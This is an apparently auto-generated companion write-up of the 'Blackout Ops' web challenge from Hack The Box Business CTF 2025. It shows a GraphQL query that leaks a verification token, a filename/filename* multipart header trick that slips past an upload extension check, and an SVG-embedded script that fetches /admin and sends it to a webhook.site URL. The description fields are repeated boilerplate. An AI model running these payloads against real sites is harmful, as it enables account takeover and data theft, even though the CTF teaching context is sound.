# Blackout Ops

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C34D6B4FE3EF7E04`
> Repository: hackthebox/business-ctf-2025
> Original path: web/Blackout Ops/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/web/Blackout%20Ops/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Blackout Ops 5th 5 2025 Prepared By: xclow3n Challenge Author: xclow3n Difficulty: Easy Classification: Official

## Concept

Blackout Ops 5th 5 2025 Prepared By: xclow3n Challenge Author: xclow3n Difficulty: Easy Classification: Official

## Objective

Reproduce the documented solution for Blackout Ops and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Familiarity with JavaScript and HTTP requests
- Basic understanding of Cross‑Site Scripting (XSS)

## Tools

file

## Phases

### enumeration: 2. Enumerate the Verification Code via GraphQL

Inspecting the GraphQL schema in graphql/schema.js, we find: The inviteCode field holds our verification code. We can craft a simple GraphQL query to fetch it: This returns our inviteCode, which we then submit to the verification endpoint. Our account becomes verified.

Documented artifact:
type User {
    id: ID!
    email: String!
    role: String!
    inviteCode: String   # <-- the verification token
    verified: Boolean!
  }

**Expected:** POST /graphql HTTP/1.1
Host: blackouts.htb
Content-Type: application/json

{ "query": "{ user(email: \"attacker@blackouts.htb\") { inviteCode } }" }

### exploitation: 4. Bypass Multipart Validation and Upload a Malicious SVG

Researching Busboy and OpenResty multipart parsing, we discover a quirk: by adding both a normal filename and an extended filename* parameter, the server’s Lua validator can be tricked. For example: This passes the extension check (seeing .png) while the actual file is saved as an SVG. We craft an SVG payload that executes JavaScript when opened: Upload this SVG using the multipart header trick. Finally, we submit an incident report that points to our uploaded SVG’s URL and get the flag

Documented artifact:
Content-Disposition: form-data; name="file";
  filename="image.png";
  filename*=UTF-8''attack.svg

### exploitation: 4. Bypass Multipart Validation and Upload a Malicious SVG (command 2)

Researching Busboy and OpenResty multipart parsing, we discover a quirk: by adding both a normal filename and an extended filename* parameter, the server’s Lua validator can be tricked. For example: This passes the extension check (seeing .png) while the actual file is saved as an SVG. We craft an SVG payload that executes JavaScript when opened: Upload this SVG using the multipart header trick. Finally, we submit an incident report that points to our uploaded SVG’s URL and get the flag

Documented artifact:

  
    // Fetch the admin dashboard and exfiltrate via webhook
    fetch('/admin')
      .then(res => res.text())
      .then(html =>
        fetch('https://webhook.site/your-unique-id', {
          method: 'POST',
          body: btoa(html)
        })
      );

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `web/Blackout Ops/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/web/Blackout%20Ops/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
